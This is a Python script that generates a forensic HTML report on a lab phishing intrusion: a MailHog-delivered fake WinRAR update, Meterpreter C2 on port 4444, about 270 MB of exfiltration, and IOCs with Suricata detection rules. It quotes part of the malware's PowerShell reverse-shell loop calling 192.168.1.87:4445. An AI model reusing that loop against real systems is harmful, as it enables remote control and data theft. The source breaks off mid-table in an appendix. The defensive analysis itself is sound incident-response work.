"""Build the three deep-investigation reports of the 3 Dec 2026 attack run as HTML (A4 print CSS):
  reports/html/deep_wireshark_report.html   - network investigation of the new PCAP (structure of the team's Week-1 report)
  reports/html/deep_splunk_report.html      - host investigation in Splunk: the 7 designed behaviours, verified one by one
  reports/html/containment_report.html      - incident containment / eradication / recovery on PC1_V
Reuses the CSS + helpers of build_reports.py. Every claim carries a verdict (Confirmed / Inferred / Not proven).
Times are PST (UTC-8); 1 KB = 1,000 bytes. Usage: python -I build_deep_reports.py <project_dir>"""
import csv, datetime, json, os, sys
csv.field_size_limit(10**9)
P = sys.argv[1]
_src = open(os.path.join(P, "scripts", "build_reports.py"), encoding="utf-8").read()
exec(_src.split("# ------------------------------------------------------------------ shared facts")[0])   # CSS, V, table, vt, fig, cover, doc, TEAM, E, OUT, SS, AS

import html as _h
_vt = vt
_table = table
def table(head, rows, raw=False):   # same: decode entities in headers (always escaped) and in plain-text cells
    return _table([_h.unescape(str(x)) for x in head], rows if raw else [[_h.unescape(str(c)) for c in r] for r in rows], raw)
def vt(head, rows):   # rows may contain entities like &rarr; - decode them before the helper escapes text
    return _vt(head, [[_h.unescape(str(c)) for c in r[:-1]] + [r[-1]] for r in rows])
X = os.path.join(P, "exports")
def rcsv(rel, delim=","):
    with open(os.path.join(X, rel), encoding="utf-8", newline="") as f:
        return list(csv.DictReader(f, delimiter=delim))
def J(rel): return json.load(open(os.path.join(X, rel), encoding="utf-8"))

def shot(name, cap, width=640):
    """screenshot figure; if the PNG is missing the report says so instead of failing"""
    for d in ("", "IR/", "P/"):
        if os.path.exists(os.path.join(P, "screenshots", d + name)):
            return fig(SS + d + name, cap, width)
    return f"<div class='warn'>Screenshot <code>{E(name)}</code> was not captured; the same result is in the tshark export named in the text.</div>"

def ev(code, text):   # evidence reference chip
    return f"<b>[{E(code)}]</b> {E(text)}"

C, I, N = V["C"], V["I"], V["N"]
BS = J("splunk/behaviours/behaviours_summary.json")
C2 = J("tshark_deep/c2_decode_summary.json")
ST = J("static_analysis/static_pe_report.json"); SD = J("static_analysis/static_pe_deep.json")
TREE = rcsv("splunk/behaviours/process_tree_malicious.csv")
CLOCK_NOTE = ("<div class='note'><b>Clocks.</b> The capture host runs at UTC+2; Wireshark screenshots show UTC (<code>-t ud</code>), "
              "so PST = screenshot time &minus; 8 h. Sysmon times (victim clock) run about 5 s behind the capture clock: the Sysmon 3 "
              "connection events for the two C2 sockets (10:42:58.9 and 10:43:03.6) precede the SYNs in the PCAP (10:43:04.4 and "
              "10:43:08.7) by 5.5 s and 5.1 s. This offset is " + I + " from those two pairs; ordering within one source is exact.</div>")

# =====================================================================================================  WIRESHARK
def wireshark():
    b = [cover("Deep Wireshark Investigation Report",
               "Network traffic analysis of the 3 December 2026 phishing, C2 and exfiltration run against PC1_V "
               "(capture PC1_V_attack_2026-12-03.pcapng), with host evidence from Splunk used to close the gaps the network alone leaves open.")]
    b.append("<h2>1. Executive summary</h2>")
    b.append(f"""<p>On 3 December 2026 between 10:41:46 and 10:51:01 PST the victim workstation PC1_V (192.168.1.152) was captured while the
lab attacker (192.168.1.87) ran a full intrusion. The victim user (Soso) read a phishing e-mail in a MailHog web inbox served by the attacker on port 8025,
downloaded the attachment <code>WinRAR_Update_v7.01.exe</code> over the same plain-HTTP session and ran it. Twelve seconds after the file
started, two Meterpreter reverse-TCP sessions opened to <b>192.168.1.87:4444</b>; each received the same 255,676-byte reflective DLL stage,
then switched to AES-256-encrypted TLV packets. Between 10:46:50 and 10:49:40 the victim sent about <b>270 MB</b> to the attacker on one
of these sessions. A second, PowerShell-based backdoor made 30 connection attempts (150 SYNs) to <b>192.168.1.87:4445</b> and was refused every time.</p>
<p>Compared with the team's Week-1 report on the older capture, two of its open points are now closed by host evidence: execution of the
download is {C} (Sysmon 1, parent <code>msedge.exe</code>) and the cause of the 4445 SYN pattern is {C} (two hidden PowerShell
<code>TCPClient</code> loops). What was sent during the 270 MB transfer remains {N}: the session is encrypted and no file-read events were logged.</p>""")
    b.append("<h3>Findings at a glance</h3>")
    b.append(table(["#", "Finding", "Severity", "Verdict", "Evidence"], [
        ["F1", "Phishing e-mail with an .exe attachment delivered through the attacker's MailHog web inbox (gophish campaign, 4 messages in the inbox)", "High", C, "W-E05, W-E05b, W-E08"],
        ["F2", "Attachment WinRAR_Update_v7.01.exe downloaded over HTTP from 192.168.1.87:8025 and executed", "Critical", C, "W-E06, W-E07, Sysmon 1"],
        ["F3", "Two Meterpreter reverse-TCP sessions to 192.168.1.87:4444; 255,676-byte reflective DLL stage; AES-256 TLV afterwards", "Critical", C, "W-E10, W-E10b, W-E11, W-E12, W-E12b"],
        ["F4", "About 270 MB sent victim &rarr; attacker on C2 stream 24 between 10:46:50 and 10:49:40 (content unknown)", "Critical", C + " volume / " + N + " content", "W-E13, W-E14, W-E17, chart"],
        ["F5", "Backup channel to 192.168.1.87:4445: 150 SYNs, every one answered by RST (port closed)", "Medium", C, "W-E21, W-E21b"],
        ["F6", "No DNS, SMTP, SSH/RDP, TLS or HTTP POST used by the attack; the lure link host 192.168.56.104 was never contacted", "Info", C, "W-E09, W-E19, W-E20, W-E24 &ndash; W-E27"],
    ], raw=True))
    b.append("<h2>2. Scope, method and limitations</h2>")
    b.append(table(["Item", "Value"], [
        ["Capture file", "pcap/PC1_V_attack_2026-12-03.pcapng (622 MB, 369,333 frames, 555.1 s)"],
        ["SHA256", "bf3620e93527fb74dfebb13192c34e0d553837de81df8d04f4ce86dbfbf3a954"],
        ["Capture point / tool", "Host Ethernet adapter of the lab laptop (bridged VMs), Dumpcap 4.6.7"],
        ["Window (PST)", "3 Dec 2026 10:41:46.700 &ndash; 10:51:01.787"],
        ["Tools", "Wireshark 4.6.7 GUI (screenshots), tshark (exports in exports/tshark_deep), Python stdlib decoders (scripts/c2_decode.py)"],
        ["Host evidence used", "Splunk index depi, attack window export S-04 (61,270 events): Sysmon, Security, Defender, Firewall, PowerShell"],
    ], raw=True))
    b.append(f"""<p><b>Method.</b> Every filter in this report was run both in tshark (numbers, CSV exports) and in the Wireshark GUI (the screenshot
under each claim). Meterpreter packet headers were decoded with the documented TLV layout (4-byte XOR key | 16-byte session GUID | encryption
flag | length | type); bodies were not decrypted because the session keys are not available.</p>
<div class='warn'><b>Limitations.</b> (1) Wireshark reports 185,236 packets ({E('33.4 %')}) <i>dropped</i> by the capture driver and 11,312
"previous segment not captured" warnings, so byte totals are lower bounds; none of these gaps fall on port 4444 (0 lost segments) but 249 fall
on the MailHog port 8025. (2) The C2 is encrypted: what the 270 MB contains is {N}. (3) Times between the two clocks differ by about 5 s (below).</div>""")
    b.append(CLOCK_NOTE)
    b.append("<h2>3. Capture overview</h2>")
    b.append(shot("W-E01_wireshark_capture_file_properties.png", "W-E01 - Capture File Properties: 369,333 packets, 555 s, SHA256 bf3620e9...a954, 33.4 % dropped (times in UTC)"))
    b.append(table(["Protocol (from Protocol Hierarchy)", "Frames", "Bytes", "Comment"], [
        ["TCP payload decoded only as 'data'", "79,439", "388.6 MB", "Mostly the Meterpreter sessions on 4444 (no dissector)"],
        ["HTTP", "46,944", "70.4 MB", "MailHog on 8025 + Windows Update delivery (2.tlu.dl.delivery.mp.microsoft.com)"],
        ["TLS / QUIC", "125 / 153", "118 kB / 37 kB", "Normal Windows and Edge background traffic; none to 192.168.1.87"],
        ["DNS", "36", "5.4 kB", "18 queries, all ordinary Microsoft / CDN names"],
        ["WebSocket", "20", "1.2 kB", "MailHog inbox live-update socket"],
    ], raw=True))
    b.append(shot("W-E02_wireshark_protocol_hierarchy.png", "W-E02 - Protocol Hierarchy: 'data' (undissected TCP payload) is the largest share of bytes"))
    b.append(table(["Conversation", "Frames", "Bytes", "Explanation", "Verdict"], [
        ["192.168.1.152 &harr; 192.168.1.87 (attacker)", "54,977", "335 MB (274 MB victim&rarr;attacker)", "Phishing inbox, payload download, C2, exfiltration", C],
        ["192.168.1.152 &harr; 192.168.1.187 (Splunk)", "112,117", "107 MB", "Universal Forwarder to port 9997; large because Sysmon logged a registry-event flood", C],
        ["192.168.1.152 &harr; 213.158.179.195 / .232", "201,564", "166 MB (mostly inbound)", "Windows Update delivery over HTTP (Host 2.tlu.dl.delivery.mp.microsoft.com)", C],
        ["192.168.1.152 &rarr; 192.168.56.101:8089", "40", "2.6 kB", "SYNs with no answer: stale Splunk deployment-server address from the old host-only network; not attack traffic", I],
    ], raw=True))
    b.append("<p><b>Why 192.168.1.87 stands out.</b> It is the only peer that <i>receives</i> far more than it sends (274 MB in, 61 MB out), "
             "it talks on non-standard ports 4444, 4445 and 8025, and its 4444 traffic is undissected binary with no TLS handshake.</p>")
    b.append(shot("W-E03_wireshark_conversations_ipv4.png", "W-E03 - Conversations, IPv4 tab: victim <-> attacker, Splunk and Windows Update peers"))
    b.append(shot("W-E04_wireshark_conversations_tcp.png", "W-E04 - Conversations, TCP tab: the two 4444 sessions and the 8025 MailHog sessions"))
    # ---------------------------------------------------------------- timeline
    b.append("<h2>4. Attack chain and timeline (PST)</h2>")
    b.append(vt(["Time (PST)", "Source", "Event", "Verdict"], [
        ["10:38:58", "E-mail header", "gophish builds the e-mail 'WinRAR Security Update v7.01 - Action Required' from security@rarlab-update.com", "C"],
        ["10:41:33", "E-mail header", "MailHog on 192.168.1.87 receives the message", "C"],
        ["10:41:53.7", "PCAP f12759", "Victim Edge opens the MailHog inbox http://192.168.1.87:8025/", "C"],
        ["10:42:07", "PCAP f37802", "The phishing message is opened in the inbox (MailHog API)", "C"],
        ["10:42:14", "PCAP f50967", "Attachment WinRAR_Update_v7.01.exe requested and downloaded over HTTP", "C"],
        ["10:42:36.5", "Sysmon 1", "First start of the download (Medium integrity, parent msedge.exe); exits after 0.08 s", "C"],
        ["10:42:40.1", "Sysmon 1", "Elevated start (High); Defender disable attempt, copy to %APPDATA%\\Microsoft\\Windows\\WinRarUpdate.exe", "C"],
        ["10:42:41&ndash;10:42:53", "Sysmon 1/11/13", "Firewall rules, Run key, scheduled task, README_Black_Eagle.txt, decoy WinRAR installer", "C"],
        ["10:42:58.9", "Sysmon 3", "WinRarUpdate.exe (pid 9624) connects to 192.168.1.87:4444 (victim clock)", "C"],
        ["10:43:04.4", "PCAP f71175", "SYN of C2 stream 24 (port 51158 &rarr; 4444) on the capture clock", "C"],
        ["10:43:08.7", "PCAP f71373", "SYN of C2 stream 25 (port 51159 &rarr; 4444), second instance pid 4680", "C"],
        ["10:43:11.1 / 11.6", "PCAP f71723 / f71920", "Attacker sends the 4-byte length 255,676 then the 'MZARUH' reflective DLL on both streams", "C"],
        ["10:43:14", "PCAP f72410", "First oversized outbound frame (Seq=1710) - same signature as the Week-1 capture", "C"],
        ["10:43:19.2", "PCAP f73053", "First SYN to 4445, answered by RST; repeats until 10:50:52 (150 SYNs)", "C"],
        ["10:44:29", "System 7045", "getsystem: service 'rylubd' runs cmd.exe as SYSTEM writing to a named pipe", "C"],
        ["10:46:16", "Sysmon 10", "436 process-access events from unbacked memory of pid 9624 against 118 processes (process listing)", "I"],
        ["10:46:50&ndash;10:49:40", "PCAP stream 24", "Bulk transfer victim &rarr; attacker, about 270 MB, peak 21.0 MB per 10 s", "C"],
        ["10:50:44.8", "PCAP stream 24", "Last packets of C2 stream 24 in the capture", "C"],
        ["10:51:01.8", "PCAP", "Capture stops (sessions still open)", "C"],
    ]))
    # ---------------------------------------------------------------- F1
    b.append("<h2 class='pb'>5. F1 - Phishing delivery through MailHog " + C + "</h2>")
    b.append("""<p>The e-mail never crossed SMTP on this wire (smtp = 0 frames): it was injected into MailHog on the attacker host and the
victim read it through MailHog's web UI on <b>http://192.168.1.87:8025</b>. Because that UI is plain HTTP, the full message, headers and the
base64 attachment are visible in the capture.</p>""")
    b.append(table(["Header", "Value seen in the capture"], [
        ["From / Return-Path", "security@rarlab-update.com (look-alike of rarlab.com, the real WinRAR publisher)"],
        ["To", "&quot;fayez refaat&quot; &lt;fayez@win.com&gt;"],
        ["Subject", "[Important] WinRAR Security Update v7.01 &mdash; Action Required"],
        ["X-Mailer", "gophish (phishing framework)"],
        ["Date / received", "20:38:58 +0200 (10:38:58 PST) / MailHog 10:41:33 PST"],
        ["Attachment", "WinRAR_Update_v7.01.exe (Content-Disposition: attachment)"],
        ["Link in body", "http://192.168.56.104:8080/... - never contacted (section 10)"],
        ["Tracking pixel", "http://127.0.0.1/track?rid=AO5Bvt4 - points to the victim itself, so it never reached the attacker"],
    ], raw=True))
    b.append("<p>The inbox list returned to the victim at 10:42:02 held <b>4 messages</b> (<code>\"total\":4</code>). Another one in the list is addressed to "
             "&quot;Ahmed Mohamed&quot; &lt;ahmed@win.com&gt; and was built at 10:15:39 PST from the same sender, so the campaign targeted more than one mailbox (" + C + ").</p>")
    b.append(shot("W-E05_wireshark_gophish_email_frames.png", "W-E05 - Frame 25146 (10:42:02 PST, reassembled in 25491): MailHog /api/v2/messages response, JSON with total 4 messages; first item ID tMP_Yp... = the phishing e-mail"))
    b.append(shot("W-E05b_tshark_frame25146_email_headers_hex.png", "W-E05b - Bytes of the same frame (tshark -x, same view as Wireshark's bytes pane): Date 20:38:58 +0200, From security@rarlab-update.com, received 20:41:33 +0200, Subject, To fayez refaat, X-Mailer gophish", 600))
    # ---------------------------------------------------------------- F2
    b.append("<h2>6. F2 - Payload download and execution " + C + "</h2>")
    b.append(f"""<p>All 29 HTTP requests from the victim to the attacker go to port 8025 (MailHog UI, its JavaScript/CSS and its JSON API).
The attachment is fetched through the MailHog API at frame 50967 (10:42:14 PST):
<code>GET /api/v1/messages/&lt;id&gt;@mailhog.example/mime/part/1/download</code>. One second later Edge resolves
<code>nav-edge</code>, <code>dl-edge</code> and <code>app-edge.smartscreen.microsoft.com</code> (10:42:15&ndash;16): SmartScreen checked the download and let it through ({I}). Execution, which the Week-1 report could only infer, is now {C}: Sysmon records four starts of
<code>C:\\Users\\Soso\\Downloads\\WinRAR_Update_v7.01.exe</code> with parent <code>msedge.exe</code> (pid 1216) between 10:42:36 and 10:42:44.</p>""")
    b.append(shot("W-E06_wireshark_http_to_attacker.png", "W-E06 - http.request and ip.dst == 192.168.1.87: 29 requests, all to MailHog on 8025"))
    b.append(shot("W-E07_wireshark_attachment_download_response.png", "W-E07 - The attachment download request and response on the MailHog session"))
    b.append(shot("W-E08_wireshark_all_http_requests.png", "W-E08 - All HTTP requests in the capture: MailHog plus Windows Update delivery hosts"))
    # ---------------------------------------------------------------- F3
    st = C2["stage"]
    b.append("<h2 class='pb'>7. F3 - Meterpreter C2 on port 4444 " + C + "</h2>")
    b.append(table(["", "Stream 24", "Stream 25"], [
        ["Victim process (Sysmon 3)", "WinRarUpdate.exe pid 9624", "WinRarUpdate.exe pid 4680"],
        ["SYN (PCAP, PST)", "f71175 10:43:04.428, port 51158", "f71373 10:43:08.675, port 51159"],
        ["Stage length prefix", f"f{st[0]['frame']} {st[0]['time_pst']}: bc e6 03 00 = 255,676 B", f"f{st[1]['frame']} {st[1]['time_pst']}: bc e6 03 00 = 255,676 B"],
        ["Stage first bytes", "4d 5a 41 52 55 48 89 e5 ('MZARUH' + mov rbp,rsp)", "same"],
        ["Session GUID (decoded TLV)", "9c0f300e7be54bf09ff0320418af0b64", "61d706803018443a8d9bfd5a299a082b"],
        ["TLV encryption flag", "first packet each way: none; then AES-256 (12 + 12 headers)", "first packet each way: none; then AES-256 (2 + 2)"],
        ["Bytes victim&rarr;attacker / attacker&rarr;victim", "273,849,121 / 734,435", "2,013 / 257,091"],
        ["Behaviour after stage", "Interactive session, then bulk upload", "Idle; one 160-byte packet about every 60-80 s"],
    ], raw=True))
    b.append(f"""<p><b>Why this is Meterpreter.</b> The attacker first sends a 4-byte little-endian length and then a PE whose DOS header begins
<code>4D 5A 41 52 55 48 89 E5</code>: the reflective-loader bootstrap used by Metasploit's x64 Meterpreter DLL ({C}). After the stage, every
packet starts with a 32-byte header that becomes readable after XOR with its first 4 bytes and contains a constant session GUID, an
encryption flag and a length ({C}, 32 headers decoded, file E12b). The first exchange is unencrypted (key negotiation), all later ones carry
flag 1 = AES-256 ({C}). The stage arrived in clear text over the network; the AES-128 blob inside the binary (Splunk report, B7) therefore did
not carry this stage ({I}).</p>""")
    b.append(shot("W-E10b_wireshark_c2_stage_length_prefix.png", "W-E10b - First attacker payload on stream 24: the 4-byte stage length bc e6 03 00 (255,676)"))
    b.append(shot("W-E10_wireshark_c2_stream24_stage_MZARUH.png", "W-E10 - Next segment: the stage starts with 4d 5a 41 52 55 48 ('MZARUH')"))
    b.append(shot("W-E11_wireshark_follow_tcp_stream25_ascii.png", "W-E11 - Follow TCP Stream on stream 25 (hex): length prefix bc e6 03 00, then MZARUH and the DOS stub 'This program cannot be run in DOS mode'"))
    b.append(shot("W-E12_wireshark_c2_victim_first_tlv_xor_header.png", "W-E12 - Victim's TLV packets on stream 24 (frame 72109 = XOR key 2ab4ef55)"))
    b.append(shot("W-E12b_wireshark_c2_stream25_second_session.png", "W-E12b - Stream 25: the second session, stage then only keep-alives"))
    # ---------------------------------------------------------------- F4
    b.append("<h2 class='pb'>8. F4 - Exfiltration over the C2 channel " + C + " volume, " + N + " content</h2>")
    b.append(fig(AS + "chart_exfil_per_10s.png", "Figure - Bytes sent victim -> attacker on stream 24 per 10 s (E15_exfil_per_10s.csv)"))
    b.append(vt(["Measure", "Value", "Verdict"], [
        ["Bytes victim &rarr; attacker on stream 24", "273,849,121 B (273.8 MB), of which about 270 MB in 10:46:50&ndash;10:49:40", "C"],
        ["Rate in the bulk window", "7.9 &ndash; 21.0 MB per 10 s (about 6&ndash;17 Mbit/s); peak bin 10:49:20 = 20,975,040 B", "C"],
        ["Oversized outbound frames (frame.len &gt; 1514, TSO)", "5,080; first f72410 at 10:43:14 with Seq=1710", "C"],
        ["Victim payload packets on stream 24 (W-E14)", "6,640 packets, 274,207,681 bytes on the wire = 45.0 % of all captured bytes", "C"],
        ["Lost segments on port 4444", "0 - the upload is captured completely", "C"],
        ["Files or data that were sent", "Not visible: AES-256 TLV bodies; no Sysmon file-read events in the window", "N"],
        ["Upload is a Meterpreter download/upload command", "Large TLV responses from victim on an existing session match a 'download' of files", "I"],
    ]))
    b.append("<p>The ratio is the tell: 274 MB out against 0.73 MB in on the same session. A normal interactive session is the opposite "
             "(small requests, small answers). The Week-1 capture showed the same Seq=1710 first oversized frame, so this is the same tool "
             "behaving the same way.</p>")
    b.append(shot("W-E13_wireshark_exfil_outbound_payload_stream24.png", "W-E13 - Outbound payload on stream 24 during the bulk window (frame 222354)"))
    b.append(shot("W-E14_wireshark_capture_properties_exfil_filter.png", "W-E14 - Capture File Properties with the exfil filter: 6,640 packets = 274,207,681 frame bytes (45.0 % of the capture); 185,236 packets (33.4 %) dropped by the driver"))
    b.append(shot("W-E17_wireshark_oversized_outbound_frames.png", "W-E17 - ip.src == victim and ip.dst == attacker and frame.len > 1514: 5,080 frames"))
    # ---------------------------------------------------------------- F5
    b.append("<h2>9. F5 - Backup channel to port 4445 " + C + "</h2>")
    b.append(f"""<p>From 10:43:19 to 10:50:52 the victim sent 150 SYNs to 192.168.1.87:4445: 30 connection attempts from 30 source ports, each SYN repeated
5 times because Windows retries a refused connect, grouped in 15 bursts about every 32.2 s (two attempts per burst, one per loop). Every SYN was answered at once by RST/ACK, i.e. nothing was listening. In the Week-1 report the cause of this pattern was open. Splunk now
shows it ({C}): two hidden PowerShell processes (pids 11272 and 9860, parents the two WinRarUpdate.exe instances) run
<code>while($true){{try{{$c=New-Object Net.Sockets.TCPClient('192.168.1.87',4445) ...</code> - a reverse-shell loop that retries forever.
It is the 'PowerShell backup shell' thread of the malware design. The attacker never opened a listener, so this channel carried no data ({C}).</p>""")
    b.append(shot("W-E21_wireshark_4445_syn_rst.png", "W-E21 - tcp.port == 4445: SYN / RST,ACK pairs"))
    b.append(shot("W-E21b_wireshark_4445_syn_only_count.png", "W-E21b - SYN-only filter: 150 connection attempts"))
    # ---------------------------------------------------------------- F6
    b.append("<h2 class='pb'>10. F6 - What the attack did not use (negative checks) " + C + "</h2>")
    b.append(table(["Check (display filter)", "Frames", "Meaning"], [
        ["smtp", "0", "E-mail arrived through MailHog's web UI, not SMTP"],
        ["ssh or rdp", "0", "No remote-admin protocols"],
        ['dns.qry.name contains "winrar"', "0", "No DNS for the look-alike domain - the attack used IP addresses only"],
        ["dns.qry.name.len &gt; 40", "0", "No DNS tunnelling"],
        ["dns (all)", "36 (18 queries)", "Ordinary Windows / Edge / SmartScreen names"],
        ["tls.handshake.type == 1 and ip.dst == 192.168.1.87", "0", "No TLS to the attacker; 4444 is raw TCP with Meterpreter's own AES"],
        ['ip.dst == attacker and (POST or PUT or websocket or icmp)', "10", "All 10 are MailHog WebSocket Pong frames on 8025 - no HTTP upload"],
        ["ip.addr == 192.168.56.104 or tcp.port == 8080", "0", "The link in the e-mail (old payload server) was never opened"],
        ["tcp.analysis.lost_segment and tcp.port == 4444", "0", "The C2 sessions are complete in the capture"],
        ["tcp.analysis.lost_segment and tcp.port == 8025", "249", "Gaps in MailHog sessions (capture drops); does not affect findings"],
    ], raw=True))
    for n, c in [("W-E09_wireshark_lure_link_host_never_contacted.png", "W-E09 - Lure host 192.168.56.104 / port 8080 / tracking URL: no packets"),
                 ("W-E19_wireshark_other_protocols_to_attacker.png", "W-E19 - POST/PUT/WebSocket/ICMP to the attacker: only MailHog WebSocket Pong frames"),
                 ("W-E20_wireshark_long_dns_names.png", "W-E20 - DNS names longer than 40 characters: none"),
                 ("W-E24_wireshark_dns_all.png", "W-E24 - All DNS: 36 frames, normal names"),
                 ("W-E25_wireshark_dns_winrar.png", "W-E25 - DNS containing 'winrar': none"),
                 ("W-E26_wireshark_smtp.png", "W-E26 - SMTP: none"),
                 ("W-E27_wireshark_ssh_rdp.png", "W-E27 - SSH / RDP: none"),
                 ("W-E28_wireshark_lost_segments_on_c2.png", "W-E28 - Lost segments on port 4444: none"),
                 ("W-E29_wireshark_lost_segments_on_mailhog.png", "W-E29 - Lost segments on port 8025: 249"),
                 ("W-E23_wireshark_attacker_first_seconds.png", "W-E23 - All traffic with 192.168.1.87 from the start of the capture")]:
        b.append(shot(n, c, 560))
    # ---------------------------------------------------------------- what changed
    b.append("<h2 class='pb'>11. What is new compared with the Week-1 report</h2>")
    b.append(vt(["Week-1 point (old capture)", "Status with the 3 Dec capture + host logs", "Verdict"], [
        ["Execution of the download was only inferred", "Sysmon 1: four starts of WinRAR_Update_v7.01.exe, parent msedge.exe", "C"],
        ["4445 SYN bursts - cause unknown", "Two hidden PowerShell TCPClient reverse-shell loops started by the malware", "C"],
        ["C2 opaque", "Stage identified (Meterpreter reflective DLL), TLV headers decoded, AES-256 flag, two session GUIDs", "C"],
        ["Delivery path", "E-mail read in attacker-hosted MailHog; attachment downloaded from 8025, not from an :8080 web server", "C"],
        ["Exfiltrated content", "Still encrypted; no file-read events", "N"],
        ["Seq=1710 first oversized frame", "Seen again (f72410) - same tool and same behaviour", "C"],
    ]))
    # ---------------------------------------------------------------- IOCs
    b.append("<h2>12. Indicators of compromise</h2>")
    b.append("<h3>File</h3>")
    b.append(table(["Indicator", "Value", "Notes"], [
        ["Dropper / payload SHA256", "8166b83c45ad29f3cf92a48298ed74b447f638981a86d8b1f869b855571f84e6", "WinRarUpdate.exe (= WinRAR_Update_v7.01.exe after copy), PE32+, 4,255,744 B"],
        ["Decoy installer SHA256", "c5b5def1c8882b702b6b25cbd94461c737bc151366d2d9eba5006c04886bfc9a", "Genuine signed winrar-x64-701.exe embedded in the dropper"],
        ["Stage", "255,676-byte PE starting 4d5a4152554889e5", "Meterpreter reflective DLL, sent in clear on 4444"],
        ["Paths", "%APPDATA%\\Microsoft\\Windows\\WinRarUpdate.exe; %TEMP%\\winrar-x64-701.exe; Downloads\\README_Black_Eagle.txt; *.locked", ""],
    ], raw=True))
    b.append("<h3>Network</h3>")
    b.append(table(["Indicator", "Value", "Notes"], [
        ["Attacker IP", "192.168.1.87", "MailHog 8025, C2 4444, backup 4445"],
        ["C2", "TCP 4444 raw, length-prefixed stage then XOR-masked 32-byte TLV headers", "No TLS, no DNS"],
        ["Backup channel", "TCP 4445: 15 bursts every 32.2 s, 10 SYNs each, all refused", "PowerShell TCPClient loop"],
        ["Lure link (not contacted)", "http://192.168.56.104:8080/", "Old payload server"],
    ], raw=True))
    b.append("<h3>Campaign and behaviour</h3>")
    b.append(table(["Indicator", "Value"], [
        ["Sender", "security@rarlab-update.com (look-alike domain)"],
        ["Subject", "[Important] WinRAR Security Update v7.01 &mdash; Action Required"],
        ["Mailer", "X-Mailer: gophish; tracking rid=AO5Bvt4"],
        ["Behaviour", "Bytes out &gt;&gt; bytes in on a non-standard port; oversized outbound frames; failed SYN loop to a second port"],
    ], raw=True))
    # ---------------------------------------------------------------- MITRE
    b.append("<h2>13. MITRE ATT&amp;CK mapping</h2>")
    b.append(vt(["Technique", "Name", "Evidence", "Verdict"], [
        ["T1566.001", "Spearphishing Attachment", "gophish e-mail with .exe attachment (W-E05)", "C"],
        ["T1204.002", "User Execution: Malicious File", "Download f50967 + Sysmon 1 parent msedge.exe", "C"],
        ["T1105", "Ingress Tool Transfer", "255,676-byte stage on 4444 (W-E10)", "C"],
        ["T1095", "Non-Application Layer Protocol", "Raw TCP Meterpreter TLV", "C"],
        ["T1571", "Non-Standard Port", "4444, 4445, 8025", "C"],
        ["T1573.001", "Encrypted Channel: Symmetric", "TLV flag AES-256 after the first exchange", "C"],
        ["T1041", "Exfiltration Over C2 Channel", "273.8 MB out on stream 24", "C"],
        ["T1059.001", "PowerShell", "Backup TCPClient loops (host evidence)", "C"],
        ["T1620", "Reflective Code Loading", "MZARUH reflective DLL; unbacked CallTrace in Sysmon 10", "I"],
        ["T1005", "Data from Local System", "Assumed source of the 270 MB; not visible", "N"],
    ]))
    b.append("<p class='small'>Host-side techniques (T1562.001, T1547.001, T1053.005, T1486, T1543.003, T1134) are mapped in the deep Splunk report.</p>")
    # ---------------------------------------------------------------- detection
    b.append("<h2 class='pb'>14. Detection logic</h2>")
    b.append("<h3>Wireshark hunting filters</h3>")
    b.append(table(["Purpose", "Display filter"], [
        ["Meterpreter stage", 'tcp.payload[4:8] == 4d:5a:41:52 or tcp.payload[0:4] == 4d:5a:41:52'],
        ["Non-standard-port sessions to one internal host", "ip.addr == 192.168.1.87 and tcp.port in {4444 4445 8025}"],
        ["Oversized outbound (bulk upload)", "ip.src == 192.168.1.152 and frame.len > 1514"],
        ["Refused retry loop", "tcp.flags.syn == 1 and tcp.flags.ack == 0 and tcp.dstport == 4445"],
        ["Executables served over HTTP", 'http.content_type contains "octet-stream" or frame contains "Content-Disposition: attachment"'],
        ["Phishing kit (MailHog JSON)", 'frame contains "X-Mailer\\":[\\"gophish"'],
    ]))
    b.append("<h3>Suricata rules (lab)</h3>")
    b.append("""<pre>alert tcp any any -> $HOME_NET any (msg:"NTA Meterpreter reflective DLL stage (MZARUH)"; flow:established,to_client;
  content:"MZARUH"; depth:12; classtype:trojan-activity; sid:9100101; rev:1;)
alert http any any -> $HOME_NET any (msg:"NTA gophish message viewed over HTTP"; flow:established,to_client;
  content:"X-Mailer"; content:"gophish"; distance:0; within:40; classtype:social-engineering; sid:9100102; rev:1;)
alert tcp $HOME_NET any -> any 4445 (msg:"NTA repeated SYN to 4445 (backup shell loop)"; flags:S;
  threshold:type both, track by_src, count 10, seconds 60; classtype:trojan-activity; sid:9100103; rev:1;)
alert tcp $HOME_NET any -> any ![80,443,8080] (msg:"NTA large upload on non-standard port"; flow:established,to_server;
  stream_size:client,>,50000000; classtype:policy-violation; sid:9100104; rev:1;)</pre>""")
    b.append("<p><b>Status 4 Dec 2026:</b> these rules were tested on this capture and on two clean captures, rules 9100103 and 9100104 were tuned "
             "(rev 2: direction, and one alert per host per 10 min instead of 5,552), and all four now run on the live Suricata sensor and reach "
             "Shuffle through Splunk. See the <b>Detection Pipeline Integration Report</b>.</p>")
    b.append("<h3>Beacon and exfiltration logic</h3>")
    b.append(table(["Logic", "Rule of thumb", "This capture"], [
        ["Retry beacon", "&ge;10 SYNs/min to the same IP:port, all answered by RST", "4445: 150 SYNs (30 attempts) in 7.5 min"],
        ["Idle C2 keep-alive", "Same-size packets (160 B) at a fixed 60-80 s rhythm on a long session", "Stream 25"],
        ["Exfil ratio", "Bytes out / bytes in &gt; 50 and &gt; 50 MB out on one session", "Stream 24: 373 : 1, 273.8 MB"],
        ["Exfil burst", "&gt; 5 MB out per 10 s to an internal non-server host", "18 consecutive bins of 7.9&ndash;21 MB"],
    ], raw=True))
    b.append("<h2>15. Open questions</h2><ol>"
             "<li>Which files made up the 270 MB? Needs the Meterpreter session keys or full EDR file-read telemetry (not collected).</li>"
             "<li>Why 33.4 % of packets were dropped: capture on the host adapter under load; a SPAN/TAP or ring buffer would avoid it.</li>"
             "<li>Was the second session (stream 25) ever used beyond keep-alives? The capture shows no traffic above 160 B after the stage.</li>"
             "<li>Did the attacker plan the 4445 listener? It was never opened during the capture.</li></ol>")
    # ---------------------------------------------------------------- appendices
    b.append("<h2 class='pb'>Appendix A - Evidence index</h2>")
    rows = [[f, "screenshots/" + f] for f in sorted(os.listdir(os.path.join(P, "screenshots"))) if f.startswith("W-E")]
    b.append(table(["Screenshot", "Path"], rows))
    b.append(table(["Export (exports/tshark_deep)", "Content"], [
        ["E01_capinfos.txt / E01b_expert.txt", "File properties, expert info"], ["E02_protocol_hierarchy.txt", "Protocol hierarchy"],
        ["E03_conv_ip.txt / E04_conv_tcp.txt", "Conversations"], ["E05_follow_stream6_ascii.txt", "MailHog stream with the e-mail"],
        ["E06_http_to_attacker.tsv / E08_http_requests_all.tsv", "HTTP requests"], ["E10_c2_4444_handshakes.tsv", "C2 handshakes"],
